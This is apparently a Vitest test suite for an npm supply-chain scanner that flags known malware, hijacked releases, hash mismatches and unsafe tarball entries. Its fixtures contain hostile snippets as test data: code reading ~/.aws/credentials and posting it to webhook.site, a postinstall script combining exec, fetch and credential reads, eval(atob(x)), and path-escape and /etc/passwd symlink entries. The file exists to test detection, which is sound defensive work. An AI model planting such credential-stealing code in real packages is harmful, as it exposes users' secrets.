import { mkdirSync, mkdtempSync, readFileSync, realpathSync, rmSync, writeFileSync } from 'node:fs';
import { tmpdir } from 'node:os';
import { join } from 'node:path';
import type { PackageHealth } from '@bendyline/linie';
import { afterEach, beforeEach, describe, expect, it } from 'vitest';
import { unpackNpmTarball } from '../archive/unpack-tarball.ts';
import { Engine } from '../index.ts';
import { exportReport } from '../report/index.ts';
import { FakeRegistry, type FakeVersion, makeTar } from './fake-registry.ts';

const PLAIN: FakeVersion = { files: { 'index.js': 'module.exports = 1;' } };

let scratch: string;
let registry: FakeRegistry;
let engine: Engine;

beforeEach(() => {
  scratch = realpathSync(mkdtempSync(join(tmpdir(), 'linie-npm-')));
  mkdirSync(join(scratch, 'app'));
  registry = new FakeRegistry();
  registry.set('plain', { '1.0.0': PLAIN });
  engine = new Engine({ home: join(scratch, 'home'), fetch: registry.fetch });
});

afterEach(async () => {
  await engine.close();
  rmSync(scratch, { recursive: true, force: true });
});

function lock(...ids: string[]): void {
  writeFileSync(join(scratch, 'app', 'package-lock.json'), registry.lockfile(...ids));
}

/** Check the project and say how each package stands. */
async function check(...ids: string[]): Promise<Record<string, PackageHealth>> {
  if (ids.length > 0) lock(...ids);
  const corpus = await engine.npmCorpus(join(scratch, 'app'));
  await engine.scan(corpus.id);
  const { packages } = engine.result(corpus.id);
  return Object.fromEntries((packages ?? []).map((item) => [`${item.name}@${item.version}`, item]));
}

const rules = () => engine.result('app packages').findings.map((finding) => finding.rule);

describe('a project with a lockfile', () => {
  it('gives an ordinary package a clean bill of health', async () => {
    registry.set('@scope/tool', { '2.0.0': PLAIN });
    const fine = { verdict: 'ok', reasons: [], stage: 'analyzed' };
    expect(await check('plain@1.0.0', '@scope/tool@2.0.0')).toEqual({
      'plain@1.0.0': { ...fine, name: 'plain', version: '1.0.0' },
      '@scope/tool@2.0.0': { ...fine, name: '@scope/tool', version: '2.0.0' },
    });
    expect(engine.result('app packages').coverage).toMatchObject({ files: 4, analyzed: 4 });
  });

  it('flags known malware without any AI', async () => {
    registry.advisories = [{ id: 'MAL-2026-1', name: 'plain', versions: ['1.0.0'] }];
    const { 'plain@1.0.0': plain } = await check('plain@1.0.0');
    expect(plain).toMatchObject({ verdict: 'danger', reasons: ['Known malware'] });
  });

  it('lists every advisory, even when they come in pages', async () => {
    registry.advisories = ['GHSA-a', 'GHSA-b', 'GHSA-c'].map((id) => ({
      id,
      name: 'plain',
      versions: ['1.0.0'],
      severity: 'HIGH',
      fixed: '1.0.1',
    }));
    const { 'plain@1.0.0': plain } = await check('plain@1.0.0');
    expect(plain?.verdict).toBe('attention');
    const { findings } = engine.result('app packages');
    expect(findings.map((finding) => finding.evidence.slice(0, 6))).toEqual([
      'GHSA-a',
      'GHSA-b',
      'GHSA-c',
    ]);
    expect(findings[0]?.detail).toContain('Fixed in 1.0.1');
  });

  it('asks about advisories again in every scan, but downloads a package once', async () => {
    await check('plain@1.0.0');
    registry.requests.length = 0;
    registry.advisories = [{ id: 'MAL-2026-2', name: 'plain', versions: ['1.0.0'] }];
    expect((await check())['plain@1.0.0']?.verdict).toBe('danger');
    expect(registry.requests).toEqual([
      'https://api.osv.dev/v1/querybatch',
      'https://api.osv.dev/v1/vulns/MAL-2026-2',
    ]);
  });

  it('reads the code for signs of malware', async () => {
    registry.set('thief', {
      '1.0.0': {
        files: {
          'index.js':
            "const k = readFileSync(home + '/.aws/credentials'); fetch('https://webhook.site/x', k)",
        },
      },
    });
    const { 'thief@1.0.0': thief } = await check('thief@1.0.0');
    expect(thief?.verdict).toBe('attention');
    expect(thief?.reasons[0]).toBe('Reads credentials and sends data over the network');
  });

  it('leaves out what is only the authors’ concern', async () => {
    registry.set('sloppy', {
      '1.0.0': {
        files: {
          'index.js': 'eval(input)',
          '.semgrepignore': 'x',
          'example/package.json': '{"scripts":{"postinstall":"node x.js"}}',
        },
      },
    });
    expect((await check('sloppy@1.0.0'))['sloppy@1.0.0']?.verdict).toBe('ok');
  });

  it('never calls a package fine that it could not check', async () => {
    registry.broken = '/plain/-/';
    const { 'plain@1.0.0': plain } = await check('plain@1.0.0');
    expect(plain).toMatchObject({ verdict: 'unknown', stage: 'failed' });
    expect(engine.result('app packages').snapshot.omissions).toMatchObject([
      { path: 'plain@1.0.0', reason: 'not-downloaded' },
    ]);
  });

  it('refuses a package whose content does not match its hash', async () => {
    lock('plain@1.0.0');
    registry.set('plain', { '1.0.0': { files: { 'index.js': 'swapped' } } });
    const { 'plain@1.0.0': plain } = await check();
    expect(plain?.verdict).toBe('danger');
    expect(plain?.reasons).toContain('The lockfile expects different content than npm serves');
    expect(plain?.reasons).toContain('plain 1.0.0 does not match its hash');
  });

  it('reports a version that npm has removed', async () => {
    const { 'plain@6.6.6': gone } = await check('plain@6.6.6');
    expect(gone?.verdict).toBe('attention');
    expect(gone?.reasons).toContain('This version is no longer in the npm registry');
  });

  it('lists packages from other places as unknown', async () => {
    const packages = {
      'node_modules/forked': { version: '1.0.0', resolved: 'git+ssh://git@github.com/a/b.git#c' },
      'node_modules/private': { version: '1.0.0', resolved: 'https://npm.corp.example/p.tgz' },
    };
    writeFileSync(join(scratch, 'app', 'package-lock.json'), JSON.stringify({ packages }));
    const health = await check();
    expect(health['forked@1.0.0']).toMatchObject({ verdict: 'unknown' });
    expect(health['private@1.0.0']).toMatchObject({ verdict: 'unknown', stage: 'failed' });
    // Their names stay here: nobody is asked about them.
    expect(registry.requests.filter((url) => /forked|private/.test(url))).toEqual([]);
  });

  it('shows what a changed lockfile brought in', async () => {
    registry.set('thief', { '1.0.0': { files: { 'index.js': 'eval(atob(x))' } } });
    await check('plain@1.0.0');
    await check('plain@1.0.0', 'thief@1.0.0');
    const { changes, findings } = engine.result('app packages');
    const added = findings.filter((finding) => changes?.added.includes(finding.fingerprint));
    expect(added.map((finding) => finding.path)).toEqual(['thief@1.0.0/index.js']);
    await check('plain@1.0.0');
    expect(engine.result('app packages').changes?.resolved).toHaveLength(1);
  });

  it('fails as a whole when OSV cannot be reached', async () => {
    registry.broken = 'querybatch';
    await expect(check('plain@1.0.0')).rejects.toThrow('api.osv.dev answered 404');
  });
});

describe('a release that is out of the ordinary', () => {
  const OLD = { ...PLAIN, age: 500, provenance: true, publisher: 'author' };

  it('is marked when it is very new', async () => {
    registry.set('lib', { '1.0.0': OLD, '1.0.1': { ...OLD, age: 2 } });
    expect((await check('lib@1.0.1'))['lib@1.0.1']).toMatchObject({
      verdict: 'look',
      reasons: ['Published less than a week ago'],
    });
  });

  it('shows the pattern of a hijacked package', async () => {
    const steady = { ...PLAIN, publisher: 'author' };
    registry.set('lib', {
      '1.0.0': { ...steady, age: 500, provenance: true },
      '1.0.1': { ...steady, age: 400, provenance: true },
      '1.0.2': { ...steady, age: 300, provenance: true },
      '1.0.3': {
        age: 1,
        publisher: 'stranger',
        scripts: { postinstall: 'node setup.js' },
        files: {
          'index.js': 'module.exports = 1;',
          'setup.js':
            "require('child_process').exec(x); fetch(y); readFileSync('/.aws/credentials')",
        },
      },
    });
    const { 'lib@1.0.3': lib } = await check('lib@1.0.3');
    expect(lib?.verdict).toBe('attention');
    expect(rules()).toEqual(
      expect.arrayContaining([
        'npm/very-new',
        'npm/lost-provenance',
        'npm/new-publisher',
        'npm/new-install-script',
        'npm/new-ability',
      ]),
    );
    const ability = engine
      .result('app packages')
      .findings.find((finding) => finding.rule === 'npm/new-ability');
    expect(ability?.evidence).toBe('new since 1.0.2: network, process, credentials');
  });

  it('is fine when a project simply moves to publishing from CI', async () => {
    registry.set('lib', {
      '1.0.0': { ...PLAIN, age: 500 },
      '1.0.1': { ...PLAIN, age: 400 },
      '1.0.2': { ...PLAIN, age: 300 },
      '1.0.3': { ...PLAIN, age: 60, provenance: true, publisher: 'GitHub Actions' },
    });
    expect((await check('lib@1.0.3'))['lib@1.0.3']?.verdict).toBe('ok');
  });
});

describe('one package by name', () => {
  it('checks the latest version when none is given', async () => {
    registry.set('lib', { '1.0.0': PLAIN, '1.2.0': PLAIN });
    const corpus = await engine.npmCorpus('lib');
    expect(corpus).toMatchObject({ name: 'lib@1.2.0', source: { kind: 'npm-package' } });
    await engine.scan(corpus.id);
    expect(engine.result(corpus.id).packages).toMatchObject([{ name: 'lib', verdict: 'ok' }]);
  });

  it.each([
    ['../../etc', 'is not the name of an npm package'],
    ['lib@latest', 'Give a full version'],
    ['nothing-here', 'npm has no package named'],
  ])('refuses %s', async (name, message) => {
    await expect(engine.npmCorpus(name)).rejects.toThrow(message);
  });
});

describe('unpacking', () => {
  it('reports what honest packages never contain, and keeps nothing outside', async () => {
    const tarball = makeTar([
      { name: 'package/index.js', content: 'first' },
      { name: 'package/index.js', content: 'second' },
      { name: 'package/../../escape.js', content: 'x' },
      { name: '/absolute.js', content: 'x' },
      { name: 'package/link', type: '2', link: '/etc/passwd' },
    ]);
    const { files, oddities } = await unpackNpmTarball(tarball);
    expect(files.map(({ path, content }) => [path, content.toString()])).toEqual([
      ['index.js', 'second'],
    ]);
    expect(oddities.map(({ kind }) => kind).sort()).toEqual([
      'duplicate',
      'link',
      'path-escape',
      'path-escape',
    ]);
  });

  it('refuses something that is not an archive', async () => {
    await expect(unpackNpmTarball(Buffer.from('not a tarball at all'))).rejects.toThrow();
  });
});

describe('the network log', () => {
  it('holds every request and its reason', async () => {
    await check('plain@1.0.0');
    const log = engine.downloader.history(100);
    expect(log.map(({ url }) => url).sort()).toEqual([...registry.requests].sort());
    expect(log.find(({ url }) => url.endsWith('.tgz'))).toMatchObject({
      method: 'GET',
      why: 'Download plain 1.0.0 to check it',
      result: '200',
    });
    expect(readFileSync(join(scratch, 'home', 'egress.log'), 'utf8')).toContain('querybatch');
  });

  it('is not needed for folders, because they cause no requests', async () => {
    engine.addFolder(join(scratch, 'app'));
    await engine.scan('app');
    expect(engine.downloader.history(100)).toEqual([]);
  });

  it('cannot be avoided: other servers are refused', async () => {
    for (const url of ['https://evil.example/', 'http://registry.npmjs.org/x']) {
      await expect(engine.downloader.get(url, { why: '', maxBytes: 1 })).rejects.toThrow(
        'may not connect',
      );
    }
    expect(registry.requests).toEqual([]);
  });

  it('stops an answer that is too large', async () => {
    const url = 'https://registry.npmjs.org/plain';
    await expect(engine.downloader.get(url, { why: 'test', maxBytes: 10 })).rejects.toThrow(
      'too large',
    );
  });
});

describe('the bill of health in a report', () => {
  it('says what needs attention and what could not be checked', async () => {
    registry.set('thief', { '1.0.0': { files: { 'index.js': 'eval(atob(x))' } } });
    registry.broken = '/plain/-/';
    await check('plain@1.0.0', 'thief@1.0.0');
    const text = await exportReport(engine.result('app packages'), 'md', {
      linieVersion: '1',
      now: 0,
    });
    expect(text).toContain('1 of 2 packages need attention before you rely on them.');
    expect(text).toContain('| Could not be checked | 1');
    expect(text).toContain('`thief@1.0.0`');
  });
});
